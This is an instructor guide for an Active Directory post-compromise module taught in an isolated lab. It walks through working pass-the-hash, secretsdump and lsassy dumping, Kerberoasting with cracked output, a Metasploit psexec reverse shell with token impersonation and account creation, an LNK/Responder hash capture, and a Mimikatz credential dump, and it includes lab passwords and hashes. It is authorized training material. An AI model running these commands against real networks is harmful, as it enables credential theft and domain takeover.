---
id: M08-INSTRUCTOR
title: M08 Instructor Guide
type: instructor-guide
status: validated
version: "1.0.0"
owner: TCOD
audience: [cadre]
export: exclude
last_reviewed: 2026-08-31
tags: [active-directory, post-compromise, instructor, lab-delivery]
module: M08
labs: [LAB-03]
poi_activities: [P1-M08-01, P1-M08-LAB]
reviewers:
  - technical-reviewer
  - instructional-reviewer
approved_by: TCOD
release_date: 2026-08-31
---

# M08 Instructor Guide

## Instructor Intent

Deliver M08 as the controlled conversion from M07 enumeration evidence into approved post-compromise attack validation. Students should leave with practical understanding of credential reuse, hash reuse, Kerberoasting, token impersonation, LNK-triggered authentication, GPP `cPassword` awareness, Mimikatz sensitivity, evidence control, and the M09 boundary.

Do not deliver M08 as a tool marathon. Every practical step must answer a decision question:

```text
What material do we have? What can it test? What proves the result? What risk does it create? Where do we stop?
```

## Non-Negotiable Boundaries

- LAB-03 only.
- Instructor demonstrates first; students individually follow in their isolated lab instances.
- Students may use the same controlled credential context produced by M06/M07, or instructor fallback if remediation is needed.
- Do not re-teach M06 initial access or M07 enumeration except as a short handoff.
- No bypass, evasion, stealth, obfuscation, payload mutation, AV bypass, or EDR bypass.
- No public, production, third-party, or unassigned targets.
- GPP `cPassword` remains awareness only.
- M09 owns domain-compromise depth.

## Required Environment State

| Requirement | Expected state |
|---|---|
| Lab | LAB-03 assigned isolated network |
| Domain | `lospollos.local` / `LOSPOLLOS` |
| Domain controller | `hermanos-dc` |
| Workstations | `heisenberg`, `capncook` |
| Student source | Assigned Kali attack host on the LAB-03 network |
| Starting credential context | Same controlled M06/M07 output for all students, with fallback available |
| Evidence root | `~/labs/play-ground/m08/` |
| Internet access | Not required during lab execution |
| Endpoint protection | Intentionally weakened where required by the lab; explain that normal Windows endpoint protection may detect Mimikatz-like tooling |
| Reset | Snapshots and manual cleanup ready before token, LNK, and Mimikatz sections |

Create or verify artifact folders with students:

```bash
mkdir -p ~/labs/play-ground/m08/{pass-attacks,hashes,kerberoast,tokens,lnk,mimikatz,screenshots,notes}
```

## Required Fallback Materials

Prepare fallback material before class:

- M06/M07 fallback credential context.
- Pass-the-password and pass-the-hash example outputs.
- secretsdump/NXC output-category examples with sensitive values minimized.
- Lab-generated hash file for NTLM cracking.
- Kerberoast hash file and expected cracked/fallback result.
- Token impersonation expected-output screenshots or text snippets.
- LNK trigger/capture expected-output screenshot or text snippet.
- Mimikatz output summary.
- Handoff/reset checklist for `ehrmantraut` Backup Operators and Remote Management Users membership, LNK artifacts, listeners, transferred tools, and snapshots.

## Time-Boxed Delivery Flow

| Segment                                       |   Time | Method                        | Instructor action                                                                             | Student activity                                           | Evidence                                                                        |
| --------------------------------------------- | -----: | ----------------------------- | --------------------------------------------------------------------------------------------- | ---------------------------------------------------------- | ------------------------------------------------------------------------------- |
| Opening boundary and M07 handoff              | 15 min | Discussion/check              | Confirm source, targets, credential context, evidence root, stop conditions, and M09 boundary | State context and prepare folders                          | Starting-context note                                                           |
| Pass attacks                                  | 50 min | Demo then individual practice | Demonstrate NXC password validation, hash use, Impacket role, and `Pwn3d!` interpretation     | Execute pass-the-password and pass-the-hash workflows      | NXC/Impacket result entries                                                     |
| Windows credential storage and hash workflows | 45 min | Concept/demo/practice         | Explain SAM/LSA/LSASS; demonstrate approved dump and cracking sequence                        | Follow approved dump/crack workflow and fallback if needed | Hash artifact and interpretation                                                |
| Pass-attack mitigations                       | 10 min | Discussion                    | Tie observed risk to local-admin reuse, password strength, least privilege, PAM               | Record one mitigation note                                 | Mitigation note                                                                 |
| Kerberoasting                                 | 45 min | Demo then individual practice | Demonstrate SPN/ticket/crack sequence and service-account privilege impact                    | Execute Kerberoasting and cracking/fallback                | Kerberoast result                                                               |
| Token impersonation                           | 45 min | Demo then individual practice | Prepare token condition, lead Metasploit/Incognito flow, supervise proof and reset            | Follow workflow and validate identity                      | Token Backup Operators and Remote Management Users proof and handoff/reset note |
| LNK file attacks                              | 35 min | Demo then individual practice | Explain controlled trigger, listener timing, and capture interpretation                       | Place/trigger approved artifact and capture result         | LNK observation                                                                 |
| GPP `cPassword`                               | 10 min | Concept                       | Explain historical exposure and why it is reference-only here                                 | Answer check question                                      | Oral check                                                                      |
| Mimikatz                                      | 30 min | Demo then individual practice | Explain intentionally weakened lab, detection expectation, authorized workflow, no evasion    | Follow authorized workflow                                 | Output summary                                                                  |
| Strategy and M09 handoff                      | 25 min | Review                        | Drive method-selection discussion and review evidence                                         | Complete M09 handoff note                                  | Handoff note                                                                    |
| Buffer/remediation/reset                      | 15 min | Flexible                      | Apply fallback, record remediation, validate cleanup                                          | Finish evidence and cleanup                                | Completion check                                                                |

## Segment 1 — Opening Boundary and M07 Handoff

Confirm each student is on the assigned LAB-03 network, has the approved M06/M07 credential context or fallback, understands that M08 begins after enumeration and stops before M09 domain-compromise depth, and has created the M08 evidence folders. Ask students to state source system, current domain/user context without reading a secret aloud, target range, evidence root, and one M07 finding that suggests an M08 technique.

Pause students who cannot identify source, target, credential context, or technique boundary. Provide fallback context and record remediation.

## Segment 2 — Pass Attacks

### Teaching points

- Pass-the-password tests where a known plaintext credential authenticates and what authorization it receives.
- Pass-the-hash tests whether NTLM hash material can authenticate without knowing the plaintext password.
- The NXC `Pwn3d!` indicator means the tool observed administrative-level access for that protocol/host context. It does not mean the domain is compromised.
- Password reuse, hash reuse, and local administrator reuse are related but not identical.
- A successful login with no administrative access is still valuable evidence.

### Student-facing workflow

```bash
nxc smb 10.10.10.0/24 -u w.white -p Password1  
```

```bash
impacket-secretsdump 'lospollos.local/w.white:Password1@10.10.10.20'
```

```bash
nxc smb 10.10.10.20 -u administrator -H aad3b435b51404eeaad3b435b51404ee:7facdc498ed1680c4fd1448319a8c04f --local-auth
```

#### NXC Database

`nxcdb` is NetExec’s interactive database shell. NetExec automatically stores discovered/used credentials and other protocol-specific information in SQLite databases under `~/.nxc/workspaces/`. Each workspace has separate databases such as `smb.db`, `ldap.db`, etc

```
nxcdb
```

You’ll get something like:

```
nxcdb (default) >
```

The most useful first commands are:

```
help
workspace list
proto smb
help
hosts
creds
shares
```

For example, a typical session to see what NetExec has stored:

```
$ nxcdb

nxcdb (default) > workspace list

nxcdb (default) > proto smb
nxcdb (default)(smb) > help

nxcdb (default)(smb) > hosts
nxcdb (default)(smb) > creds
nxcdb (default)(smb) > shares
```

`hosts` shows systems stored in the selected protocol database, while `creds` shows stored credentials/hashes and `shares` shows discovered SMB shares. Depending on the current NetExec version/protocol, you may also see commands such as:

```
groups
dpapi
wcc
export
clear_database
```

Use:

```
help hosts
help creds
help shares
help export
```

to see the exact syntax supported by your installed version. The current official documentation specifically recommends using `help <topic>` because commands differ between protocol databases.

##### Workspaces

NetExec separates engagements using workspaces:

```
workspace list
workspace create lab
workspace lab
workspace default
```

For example:

```
nxcdb (default) > workspace create test
nxcdb (test) > workspace default
nxcdb (default) >
```

The files themselves are stored in:

```
~/.nxc/workspaces/
```

So you can also inspect them from Linux:

```
find ~/.nxc/workspaces -maxdepth 2 -type f
```

You may see something similar to:

```
~/.nxc/workspaces/default/smb.db
~/.nxc/workspaces/default/ldap.db
~/.nxc/workspaces/default/winrm.db
```

NetExec loads the database corresponding to the selected protocol from the active workspace.
### Expected observations

| Observation | Interpretation |
|---|---|
| Authentication success only | Credential is valid for that service or host, but privilege remains limited. |
| `Pwn3d!` | Administrative access indicator in the observed NXC context. Verify identity and target. |
| Failure on one host, success on another | Credential or local-admin relationship is host-specific. |
| Domain credential works differently from local credential | Account context affects authentication path and authorization. |

## Segment 3 — Windows Credential Storage and Process Context

Use the final heading **Windows credential storage and process context**.

```text
SAM   = local account store
LSA   = security decision and policy authority
LSASS = process where LSA runs and active logon-session state may exist
```

Students do not need Windows-internals depth. They need to know why a local hash, an LSA secret, and live LSASS memory represent different evidence categories.

### Instructor demonstration

```bash
impacket-secretsdump 'lospollos.local/w.white:Password1@10.10.10.20'
```

```bash
impacket-secretsdump 'administrator@10.10.10.20' -hashes aad3b435b51404eeaad3b435b51404ee:7facdc498ed1680c4fd1448319a8c04f
```

```bash
nxc smb 10.10.10.0/24 -u w.white -p Password1 --sam

nxc smb 10.10.10.0/24 -u w.white -p Password1 --lsa

nxc smb 10.10.10.0/24 -u w.white -p Password1 -M lsassy
```

Students follow the approved sequence, record output category and evidence path, and avoid unnecessary credential exposure in notes.

### Hash cracking

```bash
echo '7facdc498ed1680c4fd1448319a8c04f' > ntlm.txt
```

```bash
hashcat -m 1000 ntlm.hash /usr/share/wordlists/rockyou.txt
```

## Segment 4 — Pass-Attack Mitigations

Keep concise: avoid reusing local administrator passwords, disable or restrict Guest and built-in Administrator where appropriate, reduce local administrator membership, use long unique passwords, use privileged access management and rotation, and reduce privileged interactive logons.

## Segment 5 — Kerberoasting

### Teaching points

- A Service Principal Name maps a service instance to the account running that service.
- An authenticated domain user can request a service ticket for an SPN-backed account.
- The service-ticket material can be attacked offline when the service account password is weak enough.
- The lab intentionally demonstrates why a service account should not be privileged as Domain Admin.
- M08 can validate the impact but does not teach broader domain-compromise follow-through.

### Student workflow

Enumeration:
```
impacket-GetUserSPNs lospollos.local/w.white:Password1 -dc-ip 10.10.10.10
```

This authenticates to the domain controller and **enumerates accounts that have Service Principal Names (SPNs)**. In practice, it tells you which domain accounts are candidates for Kerberoasting, along with SPN-related information.

Execution:

```bash
impacket-GetUserSPNs lospollos.local/w.white:Password1 -dc-ip 10.10.10.10 -request
```

On environments where **RC4 is disabled**, this one-line workflow may fail with older Impacket versions because they may attempt to use RC4 during Kerberos authentication or ticket negotiation.

Modern Active Directory configurations increasingly prefer or require **AES128/AES256**. Newer Impacket versions include options to avoid RC4, but if the installed Kali package does not support that behavior, obtain a Kerberos TGT first and then reuse the resulting credential cache:
```bash
impacket-getTGT 'lospollos.local/w.white:Password1' -dc-ip 10.10.10.10

export KRB5CCNAME=w.white.ccache

impacket-GetUserSPNs lospollos.local/w.white -k -no-pass  -dc-ip 10.10.10.10 -request
```
Here, `getTGT` obtains a TGT using an encryption type accepted by the KDC. `GetUserSPNs` then uses that cached Kerberos credential instead of performing password-based authentication again.

The **TGT encryption type and the requested service-ticket encryption type are separate**. Even if the TGT uses AES, the returned TGS may use AES or RC4 depending on the KDC policy and the target service account's supported encryption types.

Save obtained hash into a file and crack:
```text
# RC4
hashcat -m 13100 hash.txt /usr/share/wordlists/rockyou.txt -O

# AES256
hashcat -m 19700 hash.txt /usr/share/wordlists/rockyou.txt
```

>[!note] Common TGS hash prefixes
>$krb5tgs$23$...  = RC4
$krb5tgs$17$...  = AES128
$krb5tgs$18$...  = AES256

```text
$krb5tgs$18$superlab_svc$LOSPOLLOS.LOCAL$109bb0cd11023b9f520d9d19$932a5314287cc6536a943b90f0a54c8165df11e9eaa7cc7cd74df79fee398464697d7ed338f8393ab788649bb0cd3457791c3ab3fe3ebb392b0e1d7689f2037302d200f9e485672ec33b091b99f7ba349d6c91a26d042dfb81baed16ff94333cf64e07bd4ec5f0fe52662c45f9f9907dac43c0966c444d1781e51960da0a940188e75d537e49792a3eac068246b7642c70eea263e332c0320847f30df81bb2da24b05e467e7829998f0a4a3808b8db72bcfc1ee90dd8bd46f1ed3b6cca05c798da40d0b9d945bb15fdba1ddbc16e6f3c794fdb89d41f14d72cddf92844254e4285f89b931795872f219b71da4f28f65be66e312a6df03aad689ea5e8d5a40b1b076843c52a445b4e8d4efa49c271207342986a3c2b379dc9ee75ad4542af2b4808005958263568dd139ff937e86699a8c6e8082a1a2ec16f32f621eaf625718b4ba4798fcc9f39c55e857ea70adeeebb6c40fb47adaaa3b4b277b278557bcb9ff13e2cf9d3e1a61344c106479b16380984c4e990481174781ff96556f013851f84b60a6df573866551c10a2fdac89d6c37f46e2e9227f3b3bd3290e066dc0a0929404943f18fc737be1ffa397b147ee911e2fc4bbf515a7dce22c4344b701f11374067f42ca0a55c4ec7c2fb2a6e5087b87b81179ca44791c6961f791b2bc5ce56419cd7270fbb8c444bd5d60f69eb27e2a928b70ce4d52999b6ce28faa1dfc10ca3be475d97512e2920a58e815e3245b8f3ac73a0b988c3460c37b66c613df6bc4080524837029b2417aafd4c3ce1eabc8dc940937261dad2da7185369929b488d67603415728c32bed7804a87c494f8cca2ae8e826073d46211d61fe83c2b913a4e700028c7fb217cbb5be5ec8aad2087c2fd4342819a2e0ea0aec187dec85c168752d39f7e83204ab82d0781824a09ca46c3b685193da51f2ce3395330ff386660c46cf4c2543b0628e54cda702ef7382767eb18ced30b762d2d0f82a904b241059e996250c3941e0ed468d97c84870fb97b20cd26792ab1ebc19d97147754cc3b11d08e4135d559fa2ff84d54813c37cc48b8920e2f7c2995294e2cec066a4ff80a8e16da06c6492ebf9f195ed4bf9f5f6370bc914aac7c4fb3c42c402e340d4b54f8dd676c0747dd45271b5858206b8af5d0c6f07d403c7918a7f518949b5003324b21c9247e148ad2a95fea50351b3b380f6dfaaef70af07f6ed266dd156da502f0e6bd156ea622dba2e8582bc8e3d1b09f33772e6c54a0b5798ee0612bcfb6abed53476fe5f9e801b7411d272ca96bb74ee889af841d272e057aca8e1eee0566c880e795251b4db3c1a2ed81944c38ba24c9c4f012d1f92f8db5141a6fe7062e35dc0c6c2e770dd06377536f3d40a070328a85577db22a1bfcf20c6f8b8606986d51758548559d0fdeda68727c2761602d92eb9dc9e74ccc506287843d734eb956cd44e8f2aa82449226660a58ef820f970b70256418040f7b6b55e724539fd23b2a08d3fae3eff8803dc0f5fd618902b5f935fe5563b0028021fd9:MYpassword123#

Session..........: hashcat
Status...........: Cracked
Hash.Mode........: 19700 (Kerberos 5, etype 18, TGS-REP)
Hash.Target......: $krb5tgs$18$superlab_svc$LOSPOLLOS.LOCAL$109bb0cd11...021fd9
Time.Started.....: Mon Aug 31 04:18:03 2026 (16 mins, 54 secs)
Time.Estimated...: Mon Aug 31 04:34:57 2026 (0 secs)
Kernel.Feature...: Pure Kernel (password length 0-256 bytes)
Guess.Base.......: File (/usr/share/wordlists/rockyou.txt)
Guess.Queue......: 1/1 (100.00%)
Speed.#01........:    10473 H/s (12.85ms) @ Accel:117 Loops:1024 Thr:1 Vec:8
Recovered........: 1/1 (100.00%) Digests (total), 1/1 (100.00%) Digests (new)
Progress.........: 10845900/14344385 (75.61%)
Rejected.........: 0/10845900 (0.00%)
Restore.Point....: 10845198/14344385 (75.61%)
Restore.Sub.#01..: Salt:0 Amplifier:0-1 Iteration:3072-4095
Candidate.Engine.: Device Generator
Candidates.#01...: MZDIVA -> MYUTZA
Hardware.Mon.#01.: Util: 54%

Started: Mon Aug 31 04:17:26 2026
Stopped: Mon Aug 31 04:34:59 2026
```

Validating new user and credentials against subnet:
```
nxc smb 10.10.10.0/24 -u superlab_svc -p MYpassword123#
SMB         10.10.10.20     445    HEISENBERG       [*] Windows 10 / Server 2019 Build 19041 x64 (name:HEISENBERG) (domain:lospollos.local) (signing:False) (SMBv1:None)
SMB         10.10.10.30     445    CAPNCOOK         [*] Windows 10 / Server 2019 Build 19041 x64 (name:CAPNCOOK) (domain:lospollos.local) (signing:False) (SMBv1:None)
SMB         10.10.10.10     445    HERMANOS-DC      [*] Windows Server 2022 Build 20348 x64 (name:HERMANOS-DC) (domain:lospollos.local) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.10.10.20     445    HEISENBERG       [+] lospollos.local\superlab_svc:MYpassword123# (Pwn3d!)
SMB         10.10.10.30     445    CAPNCOOK         [+] lospollos.local\superlab_svc:MYpassword123# (Pwn3d!)
SMB         10.10.10.10     445    HERMANOS-DC      [+] lospollos.local\superlab_svc:MYpassword123# (Pwn3d!)
```

`superlab_svc` is domain admin - explain why this is bad practice to have service account with domain admin privileges.
## Segment 6 — Token Impersonation

### Teaching points

Tokens represent logged-on security context. Token availability depends on session state and host context. A token is not the same thing as a password or reusable hash. The lab creates a controlled condition so students can see the concept.

Two types of tokens:
- **DELEGATE** - Created for logging into a machine or using Remote Desktop
- **IMPERSONATE** - "non-interactive" such as attaching a network drive or a domain logon script

Prepare the controlled domain-admin logon condition on `hermanos-dc` as specified by the cohort procedure (login as domain admin on `hermanos-dc`).  Explain that students may follow in isolated labs. The proof account is `ehrmantraut`; student-facing notes use `<PASSWORD>`, while instructor controls the exact value `Password1@` where required. The bounded proof is to create or validate `ehrmantraut` and place the account in Backup Operators and Remote Management Users local groups, not Domain Admins, so M09 can consume the tracked backup-privileged account state.

```bash
msfconsole

msf > use exploit/windows/smb/psexec

msf exploit(windows/smb/psexec) > set payload windows/x64/meterpreter/reverse_tcp

msf exploit(windows/smb/psexec) > set rhosts 10.10.10.10

msf exploit(windows/smb/psexec) > set smbuser superlab_svc

msf exploit(windows/smb/psexec) > set smbpass MYpassword123#

msf exploit(windows/smb/psexec) > set smbdomain lospollos.local

msf exploit(windows/smb/psexec) > set lhost 10.10.10.1

msf exploit(windows/smb/psexec) > run

meterpreter > shell

C:\Windows\system32>whoami
whoami
nt authority\system

C:\Windows\system32>^C
Terminate channel 1? [y/N]  y

meterpreter > load incognito
```

Type help and show options from `icognito`:

```bash
meterpreter > help


Incognito Commands
==================

    Command                   Description
    -------                   -----------
    add_group_user            Attempt to add a user to a global group with all tokens
    add_localgroup_user       Attempt to add a user to a local group with all tokens
    add_user                  Attempt to add a user with all tokens
    impersonate_token         Impersonate specified token
    list_tokens               List tokens available under current user context
    snarf_hashes              Snarf challenge/response hashes for every token

```

```bash
meterpreter > list_tokens -u
```

```bash
meterpreter > impersonate_token lospollos\administrator
```

```powershell
meterpreter > shell
# add new user
C:\Windows\system32>net user /add ehrmantraut Password1@ /domain
# add to local backup operators
C:\Windows\system32>net localgroup "backup operators" ehrmantraut /add
# enable winRM connection
C:\Windows\system32>net localgroup "remote management users" ehrmantraut /add
# check membership in groups
C:\Windows\system32>net user ehrmantraut /domain
```

#### `net group` vs. `net localgroup`

Use **`net localgroup`** to manage membership in local or built-in groups, such as `Backup Operators`:

```
net localgroup "Backup Operators" <USERNAME> /add
```

Use **`net group`** with the `/domain` option to manage membership in Active Directory domain groups, such as `Domain Admins`:

```
net group "Domain Admins" <USERNAME> /add /domain
```

**Rule of thumb:** `net localgroup` manages local/built-in groups, while `net group ... /domain` manages domain groups.

After this segment, confirm that the proof user, Backup Operators and Remote Management Users membership are recorded as the intended M09 handoff state. If M09 will not follow in the same lab run, remove the membership/account or restore the snapshot as directed. Record the handoff or reset decision.

## Segment 7 — LNK File Attacks

LNK attacks rely on a file artifact plus a triggered interaction. In M08, the trigger is controlled by the lab participant and explained by the instructor. This is not social engineering against real users.

Login on `capncook` with `j.pinkman:Password2` and use VM screen to create a lnk file using: 
```powershell
$objShell = New-Object -ComObject WScript.shell 
$lnk = $objShell.CreateShortcut("C:\test.lnk") 
$lnk.TargetPath = "\\10.10.10.1\@test.png" 
$lnk.WindowStyle = 1 
$lnk.IconLocation = "%windir%\system32\shell32.dll, 3" 
$lnk.Description = "Test" 

$lnk.HotKey = "Ctrl+Alt+T" 
$lnk.Save()
```

>[!info] Script location
>Script code is saved on `capncook` `j.pinkman` desktop - LNK_FILE.txt

Explain that link can be also created on Kali machine and then transferred to the target;

Open Explorer and move link file to `\\hermanos-dc\BlueSky` and close explorer.

Run responder on kali machine:
```bash
sudo responder -I eth1 -dP
```

Generate a trigger -> open Explorer and navigate to `\\hermanos-dc\BlueSky`;

```text
[SMB] NTLMv2-SSP Hash     : j.pinkman::LOSPOLLOS:97390a5ac24d49c8:3764CD12FD4270658CA0674919E11BBF:010100000000000080D92F970839DD01FE08A38593ABC3C20000000002000800510047005900410001001E00570049004E002D00330041003000360047005000560051004D004E00500004003400570049004E002D00330041003000360047005000560051004D004E0050002E0051004700590041002E004C004F00430041004C000300140051004700590041002E004C004F00430041004C000500140051004700590041002E004C004F00430041004C000700080080D92F970839DD01060004000200000008003000300000000000000000000000002000005AA51950A108429E65294255EF4712822B3CFDB36699860367D2BAEC931FEEF90A0010000000000000000000000000000000000009001E0063006900660073002F00310030002E00310030002E00310030002E0031000000000000000000 
```

NXC Slinky expansion/reference:

```text
nxc smb 10.10.10.10 -d lospollos.local -u w.white -p Password1 -M slinky -o NAME=test server=10.10.10.1
```

- slinky is build in module, it will look for shared file accessible for our user, if there is it will upload the link file for us

Then validate from `capncook` - open Explorer navigate to `\\hermanos-dc\BlueSky` and check `test.lnk`.

Record share/location used, listener start time, controlled trigger time, capture or controlled absence, and cleanup/reset confirmation.

## Segment 8 — GPP `cPassword` Awareness

Deliver as awareness only. Explain that Group Policy Preferences historically allowed embedded credential material in XML files, that `cPassword` material could remain in SYSVOL after patching if old files were not cleaned up, and that M08 does not include live decryption or staged artifacts.

## Segment 9 — Credential Dumping with Mimikatz

Mimikatz is a module-based Windows credential and identity-abuse toolkit. The lab is intentionally weakened so students can observe the tool safely. Normal Windows endpoint protection may detect Mimikatz-like behavior. Evasion, obfuscation, bypass, and stealth are excluded.

Navigate to `mimikatz` location and run python http server:

```bash
python3 -m http.server 80 
```

Openn `virtualbox` and login to `capncook` using `w.white:Password1`. Open `edge` and navigate to `10.10.10.1` and download `mimikatz` - select to `keep` when downloading.cd c:us

Start `cmd` as `administrator` and navigate to `mimikatz` location then execute:
```cmd
.\mimikatz.exe

privilege::debug
sekurlsa::logonPasswords
```

Expected output:
```cmd
<SNIP>
Authentication Id : 0 ; 5556679 (00000000:0054c9c7)
Session           : CachedInteractive from 2
User Name         : Administrator
Domain            : LOSPOLLOS
Logon Server      : HERMANOS-DC
Logon Time        : 8/31/2026 2:44:56 AM
SID               : S-1-5-21-2146669661-3929778639-2536249391-500

msv :
  [00000003] Primary
  * Username : Administrator
  * Domain   : LOSPOLLOS
  * NTLM     : 920ae267e048417fcfe00f49ecbd4b33
  * SHA1     : 980b0585a46a18e462561c0dd564fa1fef27f2bf
  * DPAPI    : af278b024ba52d1694b1148831610749

tspkg :

wdigest :
  * Username : Administrator
  * Domain   : LOSPOLLOS
  * Password : (null)

kerberos :
  * Username : Administrator
  * Domain   : LOSPOLLOS.LOCAL
  * Password : P@$$w0rd!

ssp : KO
credman :
<SNIP>
```

The plaintext credential shown under Credential Manager is present because a network file share has been mounted and configured to reconnect automatically. To support this persistent connection, Windows has stored the associated credentials, allowing the password to be recovered in plaintext from the credential store.

Now we have domain admin's password.

## Segment 10 — Post-Compromise Attack Strategy

Teach the strategy as:

```text
Validated account or material → quick wins → method-specific proof → evidence → stop or handoff
```

Quick wins include Kerberoasting, secretsdump where authorized, pass-the-password/pass-the-hash, and credential-manager or saved-credential observations from earlier enumeration. If no quick wins exist, return to enumeration and preserve the question for M09/M10 rather than forcing impact.

## Mixed-Skill Pacing

All major techniques remain included. If schedule pressure occurs, compress defensive discussion, convert NXC Slinky to verbal reference, use fallback files for cracking failures, use instructor-provided expected output for isolated tool failures, and preserve evidence/reset over extra comparison content.

## Common Misconceptions

| Misconception | Correction |
|---|---|
| `Pwn3d!` means the whole domain is owned. | It indicates administrative access in the observed tool/protocol/host context. |
| A hash is only useful after cracking. | For NTLM contexts, an NT hash can be password-equivalent material for pass-the-hash. |
| Kerberoasting requires Domain Admin. | A normal authenticated domain user can request tickets for SPN-backed accounts. |
| A token is a reusable password. | A token is session/security context on a host; availability depends on logon/session state. |
| LNK attacks work automatically. | A controlled trigger or interaction is required. |
| Mimikatz training means bypass training. | M08 demonstrates controlled lab use only; bypass/evasion is excluded. |

## Completion Decision

A student is complete when required workflows are completed or supported fallback is recorded, evidence path is organized, sensitive material is handled according to course policy, the student can explain each result at method-family level, reset or cleanup status is known, and the M09 handoff note is complete.

Use [[02-modules/M08-ad-post-compromise-attacks/04-instructor-checks|M08 Instructor Checks]] for immediate-feedback questions and practical observation.
